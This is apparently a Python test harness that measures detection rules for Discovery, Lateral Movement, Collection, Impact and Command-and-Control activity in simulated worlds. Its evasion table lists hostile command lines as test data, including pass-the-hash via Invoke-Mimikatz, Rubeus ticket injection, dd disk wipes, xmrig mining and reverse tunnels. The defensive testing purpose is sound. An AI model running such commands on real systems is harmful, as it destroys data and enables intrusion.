"""Harness half of depth4 (PREREG-v14-ADDENDUM-4 P-DEPTH4): the depth world
for Discovery, Lateral Movement, Collection and Impact, the twin test over
all six worlds, the pre-registered drop rule, the C3 claim rule, cross-fire
against the older rule modules, and an evasion table. The detection content
lives in umbra_core.depth4 and is re-exported here.

Design copied from umbra_val/impair.py (variant days on clean entities of a
dedicated seeded world, >= 8 days apart per entity, the same fixed
corroboration bundle, planted benign twins), so the measured claims are
comparable with the impair and cov claims.
"""
from __future__ import annotations

import random
from dataclasses import replace

from umbra_core import depth4 as _core

globals().update({k: v for k, v in vars(_core).items()
                  if not (k.startswith("__") and k.endswith("__"))})


def _shape(rec, cmdline: str, tactic: str, sub: str, vid: str, bundle: bool = True):
    """Variant day: the command line plus the fixed corroboration bundle
    (discovery +45, categories += discovery/exec, powershell +8, first-seen
    api), deterministic, no draws. bundle=False is the ablation arm."""
    rec.known_bad = True
    rec.attack_type = "d4_" + sub.replace(".", "_") + ":" + vid
    rec.process = cmdline.split()[0]
    rec.cmdline = cmdline
    if bundle:
        rec.discovery_queries += 45
        rec.categories = list(rec.categories) + ["discovery", "exec"]
        rec.powershell += 8
        if not rec.new_api:
            rec.new_api = True
            rec.api_name = "ec2:RunInstances"


WORLD_ROW_CAP = 40   # variant + twin rows per world: ~35 clean entities, 8-day spacing, random days (59 rows failed to place)


def world_plan() -> list[tuple]:
    """[(tactic, part, subs)]: each tactic's subs, in sorted order, chunked
    so a world never carries more than WORLD_ROW_CAP variant + twin rows."""
    plan = []
    for tactic in sorted(TACTIC_TABLES):
        variants, twins = TACTIC_TABLES[tactic]
        part, cur, load = 0, [], 0
        for sub in sorted(variants):
            n = len(variants[sub]) + len(twins.get(sub, ()))
            if cur and load + n > WORLD_ROW_CAP:
                plan.append((tactic, part, tuple(cur)))
                part, cur, load = part + 1, [], 0
            cur.append(sub)
            load += n
        if cur:
            plan.append((tactic, part, tuple(cur)))
    return plan


def depth4_world(cfg, tactic: str, part: int = 0, subs=None, bundle: bool = True,
                 drop: frozenset = frozenset()):
    """The depth4 world for one (tactic, part) of world_plan() (seed offset
    DEPTH4_SEED_OFFSET + 10 x the tactic's sorted index + part). One
    variant day per variant of `subs` (subs in `drop` excluded) on a clean
    entity, then one twin day per twin (dropped subs' twins included: the
    twin test must still see them). Fixed draw order: one shuffle, one day
    draw per variant row, one per twin row.

    v14 trial-1 finding: a single world for all four tactics could not
    place 139 variants and 111 twins on ~35 clean entities with the 8-day
    spacing (87 variants and 4 twins were placed, silently). One world per
    tactic fits, and any row that cannot be placed now raises."""
    from .generate import COLLECTOR_OUTAGE_DAY, generate
    k = WORLD_SEED_INDEX[tactic]   # P-DEPTH5: frozen, adding a tactic moves no world
    if subs is None:
        subs = tuple(sorted(TACTIC_TABLES[tactic][0]))
    subs = set(subs)
    dcfg = replace(cfg, seed=cfg.seed + DEPTH4_SEED_OFFSET + 10 * k + part)
    _ents, records, registries = generate(dcfg)
    bad_users = {r.user_id for r in records if r.known_bad}
    clean = sorted({r.user_id for r in records} - bad_users)
    rng = random.Random(dcfg.seed ^ DEPTH4_SALT)
    order = list(clean)
    rng.shuffle(order)
    by_key = {(r.user_id, r.day): r for r in records}
    used: dict = {}
    injected, twins, unplaced = [], [], []

    def _pick(i, d):
        for j in range(len(order)):
            cand = order[(i + j) % len(order)]
            if (cand, d) in by_key and all(abs(d - x) >= 8 for x in used.get(cand, [])):
                return cand
        return None

    def _day():
        d = rng.randint(32, 58)
        return d + 1 if d == COLLECTOR_OUTAGE_DAY else d

    rows = [r for r in variant_rows() if r[0] == tactic and r[1] in subs]
    for i, (_t, sub, vid, cmd, tag) in enumerate(rows):
        d = _day()
        if sub in drop:
            continue           # the draw is still made: positions of others do not move
        u = _pick(i, d)
        if u is None:
            unplaced.append(("variant", sub, vid, d))
            continue
        _shape(by_key[(u, d)], cmd, tactic, sub, vid, bundle=bundle)
        used.setdefault(u, []).append(d)
        injected.append((u, d, tactic, sub, vid, tag))
    base = len(rows)
    for j, (_t, sub, tid, cmd) in enumerate(r for r in twin_rows()
                                            if r[0] == tactic and r[1] in subs):
        d = _day()
        u = _pick(base + j, d)
        if u is None:
            unplaced.append(("twin", sub, tid, d))
            continue
        r = by_key[(u, d)]
        r.process = cmd.split()[0]
        r.cmdline = cmd
        used.setdefault(u, []).append(d)
        twins.append((u, d, tactic, sub, tid))
    if unplaced:
        raise RuntimeError(f"depth4 {tactic} part {part}: could not place {len(unplaced)} rows "
                           f"on {len(clean)} clean entities: {unplaced[:5]}")
    return records, registries, sorted(injected), sorted(twins), dcfg


def benign_fires(worlds: list) -> dict:
    """{world: {sub: benign days whose cmdline fires that sub}}."""
    out = {}
    for name, records in worlds:
        hits: dict = {}
        for r in records:
            if r.known_bad:
                continue
            for t in TACTIC_TABLES:
                for sub in depth4_subs(r, t):
                    hits[sub] = hits.get(sub, 0) + 1
        out[name] = dict(sorted(hits.items()))
    return out


def twin_test(worlds: list, planted: list, drop: frozenset = frozenset()) -> dict:
    fires = benign_fires(worlds)
    live = {n: {s: c for s, c in h.items() if s not in drop} for n, h in fires.items()}
    per_sub = {s: sum(1 for t in planted if t[3] == s) for s in DEPTH4_SUBS}
    return {"benign_fires_by_sub": fires,
            "benign_fires": {n: sum(h.values()) for n, h in live.items()},
            "pass": all(not h for h in live.values()),
            "planted_twins": len(planted), "planted_per_sub": per_sub,
            "non_vacuous": all(v >= 1 for s, v in per_sub.items() if s not in drop),
            "benign_days_checked": {n: sum(1 for r in rs if not r.known_bad)
                                    for n, rs in worlds}}


def cross_fire(records) -> dict:
    """Older rule modules firing on depth4 variant days (reported so a pair
    is never double-claimed silently)."""
    from umbra_core.cov1517 import cov_subs, COV_DETECTOR_OF
    from umbra_core.exec_cred import cred_subs, exec_subs
    from umbra_core.impair import impair_subs
    hits = {}
    for r in records:
        if r.attack_type.startswith("d4_"):
            other = exec_subs(r) + cred_subs(r) + impair_subs(r)
            for det in sorted(set(COV_DETECTOR_OF.values())):
                other += cov_subs(r, det)
            if other:
                hits[r.attack_type] = sorted(set(other))
    return hits


def reverse_cross_fire() -> dict:
    """depth4 patterns firing on the OLDER modules' variant and twin
    command lines (exec_cred, impair, cov1517)."""
    from umbra_core import cov1517, exec_cred, impair
    rows = []
    for name, mod in (("exec_cred", exec_cred), ("impair", impair), ("cov1517", cov1517)):
        for row in mod.variant_rows():
            cmd = next((x for x in row if isinstance(x, str) and " " in x), "")
            rows.append((name, "variant", row[0], cmd))
    out = {}
    for name, kind, sub, cmd in rows:
        hit = sorted({s for t in TACTIC_TABLES for s in match_subs(t, cmd)})
        if hit:
            out[f"{name}:{kind}:{sub}:{cmd[:60]}"] = hit
    return out


def _measure_once(cfg, bundle, worlds, drop):
    """Every tactic's world through the shipped endpoint pipeline. Returns
    {tactic: records}, per-variant rows, the twin test over the 5 shared
    worlds plus the 4 depth4 worlds, and per-world backtests."""
    from .validate import backtest, score_all
    per_variant, planted, recs_by_tactic, bts = [], [], {}, {}
    for tactic, part, subs in world_plan():
        records, registries, injected, twins, dcfg = depth4_world(
            cfg, tactic, part, subs, bundle, drop)
        wname = f"{tactic}#{part}"
        recs_by_tactic[wname] = records
        planted += twins
        run = score_all(records, registries, dcfg)
        bt = backtest(run, records, dcfg)
        bts[wname] = {"seed": dcfg.seed, "subs": list(subs), **{k: bt[k] for k in (
            "cases", "cases_per_day", "precision_day", "recall_entity", "recall_day",
            "false_benign")}}
        fbk = run["findings_by_key"]
        case_at: dict = {}
        for c in run["cases"]:
            case_at.setdefault((c.user_id, c.day), []).append(c)
        det = DETECTOR_OF_TACTIC[tactic]
        for (u, d, _t, sub, vid, tag) in injected:
            fired = any(f.detector_id == det and f.sub_technique == sub
                        for f in fbk.get((u, d), []))
            surfaced = c3 = False
            for k in range(3):
                for c in case_at.get((u, d + k), []):
                    surfaced = True
                    if any(f.detector_id == det and f.sub_technique == sub
                           for f in (list(c.window) + list(c.findings))):
                        c3 = True
            per_variant.append({"user": u, "day": d, "tactic": tactic, "sub": sub,
                                "variant": vid, "tag": tag, "fired": fired,
                                "surfaced": surfaced, "c3": c3})
    all_worlds = worlds + [(f"depth4:{t}", r) for t, r in sorted(recs_by_tactic.items())]
    twin = twin_test(all_worlds, planted, drop)
    return recs_by_tactic, per_variant, twin, bts


def measure(cfg, bundle: bool = True, worlds=None) -> dict:
    """Apply the P-DEPTH4 claim rule, with the pre-registered drop rule:
    first pass with every sub; any sub firing on a benign day in any world
    is dropped (all its variants), and the measurement is re-run ONCE."""
    from .exec_cred import twin_worlds
    if worlds is None:
        worlds = twin_worlds(cfg)
    first_recs, first_pv, first, first_bts = _measure_once(cfg, bundle, worlds, frozenset())
    drop = frozenset(s for h in first["benign_fires_by_sub"].values() for s in h)
    if drop:
        recs, per_variant, twins, bts = _measure_once(cfg, bundle, worlds, drop)
    else:
        recs, per_variant, twins, bts = first_recs, first_pv, first, first_bts
    per_sub = {}
    for sub in DEPTH4_SUBS:
        vs = [v for v in per_variant if v["sub"] == sub]
        row = {"tactic": TACTIC_OF_DEPTH4[sub], "variants": len(vs),
               "fired": sum(v["fired"] for v in vs),
               "surfaced": sum(v["surfaced"] for v in vs),
               "c3": sum(v["c3"] for v in vs),
               "twins": twins["planted_per_sub"][sub],
               "dropped": sub in drop,
               "tags": sorted({v["tag"] for v in vs if v["tag"]})}
        row["claimed"] = bool(not row["dropped"] and row["fired"] >= 1 and row["c3"] >= 1
                              and twins["pass"] and row["twins"] >= 1)
        per_sub[sub] = row
    cross = {}
    for t, r in sorted(recs.items()):
        cross.update(cross_fire(r))
    return {
        "depth4_seed": cfg.seed + DEPTH4_SEED_OFFSET, "bundle": bundle,
        "version": DEPTH4_VERSION,
        "worlds": {t: b["seed"] for t, b in sorted(bts.items())},
        "variants_defined": len(variant_rows()), "variants_injected": len(per_variant),
        "twins_defined": len(twin_rows()), "twins_planted": twins["planted_twins"],
        "variant_fired": sum(v["fired"] for v in per_variant),
        "variant_surfaced": sum(v["surfaced"] for v in per_variant),
        "variant_c3": sum(v["c3"] for v in per_variant),
        "dropped_by_rule": sorted(drop),
        "first_pass_benign_fires_by_sub": first["benign_fires_by_sub"],
        "per_variant": per_variant, "per_sub": per_sub,
        "claims": sorted(s for s, v in per_sub.items() if v["claimed"]),
        "claims_by_tactic": {t: sorted(s for s, v in per_sub.items()
                                       if v["claimed"] and v["tactic"] == t)
                             for t in sorted(TACTIC_TABLES)},
        "skipped": dict(sorted(SKIPPED.items())),
        "twin_test": twins, "cross_fire": cross,
        "reverse_cross_fire": reverse_cross_fire(),
        "backtest": bts,
        "claim_rule": ("fired>=1 AND C3 surfaced>=1 (lag<=2, the tactic's depth4 RULE "
                       "finding for the sub in the case) AND 0 benign fires in every "
                       "world (scored, 3 holdouts, range, every depth4 world) AND planted "
                       "twins>=1; subs with any benign fire on the first pass are "
                       "dropped and the worlds re-measured once"),
    }


# Evasion table: (id, tactic, cmdline, should_fire). Rows marked False are
# documented evasions (measured limits), not bugs to be tuned away.
EVASION_CASES = [
    ("net_user_domain_extra_flag", "Discovery", "net.exe user /domain /y", False),
    # closed by v14 P-CMDNORM (cmd.exe carets stripped in a shared view)
    ("net_user_domain_caret", "Discovery", "net.exe us^er /domain", True),
    ("net_user_domain_quoted_full_path", "Discovery",
     r'"C:\Windows\System32\net.exe" user /domain', True),
    ("net_group_da_upper", "Discovery", "NET GROUP \"DOMAIN ADMINS\" /DOMAIN", True),
    ("adfind_renamed", "Discovery", "ad.exe -f (objectcategory=person)", False),
    ("aws_iam_list_users_profile", "Discovery", "aws iam list-users --profile prod", True),
    ("psexec64_creds", "Lateral Movement", "PsExec64.exe \\\\srv01 -u CORP\\a -p x cmd", True),
    ("net_use_c_share_drive_letter", "Lateral Movement", "net use Z: \\\\10.0.0.5\\C$ /user:CORP\\a pw", True),
    ("pth_via_invoke_mimikatz", "Lateral Movement",
     "powershell.exe -c Invoke-Mimikatz -Command '\"sekurlsa::pth /user:a /domain:c /ntlm:31d6cfe0d16ae931b73c59d7e0c089c0\"'", True),
    ("rubeus_renamed", "Lateral Movement", "r.exe ptt /ticket:doIF", False),
    ("rar_password_long_flag", "Collection", "rar.exe a -hpX out.rar C:\\stage", True),
    ("7z_password_space", "Collection", "7z.exe a out.7z C:\\stage -p secret", False),
    ("inbox_rule_redirect", "Collection",
     "powershell.exe -c New-InboxRule -Name x -RedirectTo a@example.net", True),
    ("dd_zero_disk_no_bs", "Impact", "dd if=/dev/zero of=/dev/sdb", True),
    ("dd_zero_disk_reordered", "Impact", "dd of=/dev/sda if=/dev/urandom bs=4M", True),
    ("xmrig_config_file", "Impact", "xmrig.exe -c config.json", False),
    # v14 P-DEPTH5 (Command and Control)
    ("ngrok_tcp_tunnel", "Command and Control", "ngrok tcp 3389", False),
    ("cloudflared_quick_tunnel", "Command and Control", "cloudflared tunnel --url http://localhost:8080", False),
    ("netsh_portproxy_abbrev", "Command and Control",
     "netsh i p a v listenport=4444 connectaddress=10.0.5.20 connectport=3389", False),
    ("ssh_reverse_combined_flags", "Command and Control", "ssh -NfR 8080:localhost:80 t@203.0.113.20", True),
    ("plink_raw_mode_not_reverse", "Command and Control", "plink.exe -raw -P 23 10.0.0.7", False),
]


def evasion_table() -> dict:
    rows = []
    for vid, tactic, cmd, expect in EVASION_CASES:
        got = bool(match_subs(tactic, cmd))
        rows.append({"variant": vid, "tactic": tactic, "expected_fire": expect,
                     "fires": got, "ok": got == expect})
    return {"rows": rows, "evades": [r["variant"] for r in rows if not r["fires"]],
            "all_as_expected": all(r["ok"] for r in rows)}
